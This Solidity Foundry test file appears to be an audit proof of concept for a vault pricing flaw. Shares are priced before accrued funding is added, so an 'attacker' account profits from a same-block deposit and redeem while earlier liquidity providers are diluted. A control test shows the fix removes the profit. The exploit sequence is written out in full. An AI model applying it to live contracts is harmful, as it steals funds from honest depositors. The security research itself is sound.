// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.19;
import "./BaseC.sol";

contract C03_DepositBeforeFunding is BaseC {
  /// deposit() prices shares with previewDeposit() BEFORE perpetualAtlanticVault.updateFunding()
  /// streams the accrued premium into _totalCollateral. A depositor who enters after a long gap
  /// buys shares at the stale (lower) price and takes part of the funding earned by earlier LPs,
  /// then exits in the same block.
  function test_C03_depositPricedBeforeUpdateFunding_stealsAccruedFunding() public {
    _bond(user, 5 ether); // premium starts streaming to LPs for the rest of epoch 0
    skip(6 days);         // nobody touched the vault meanwhile

    uint256 lp1Assets0;
    (lp1Assets0, ) = vaultLp.redeemPreview(vaultLp.balanceOf(lp1));

    weth.mint(attacker, 100 ether);
    vm.startPrank(attacker, attacker);
    weth.approve(address(vaultLp), type(uint256).max);
    uint256 shares = vaultLp.deposit(100 ether, attacker);
    (uint256 out, ) = vaultLp.redeem(shares, attacker, attacker);
    vm.stopPrank();

    uint256 profit = weth.balanceOf(attacker) - 100 ether;
    assertGt(profit, 0, "same-block deposit+redeem profits");
    emit log_named_uint("attacker profit (wei)", profit);
    out;

    // the honest LP was diluted by exactly that amount
    (uint256 lp1Assets1, ) = vaultLp.redeemPreview(vaultLp.balanceOf(lp1));
    emit log_named_uint("lp1 assets now", lp1Assets1);
  }

  /// Control: if updateFunding runs first, the same deposit+redeem gains nothing.
  function test_C03_control_updateFirst_noProfit() public {
    _bond(user, 5 ether);
    skip(6 days);
    vault.updateFunding();
    weth.mint(attacker, 100 ether);
    vm.startPrank(attacker, attacker);
    weth.approve(address(vaultLp), type(uint256).max);
    uint256 shares = vaultLp.deposit(100 ether, attacker);
    vaultLp.redeem(shares, attacker, attacker);
    vm.stopPrank();
    assertLe(weth.balanceOf(attacker), 100 ether);
  }
}
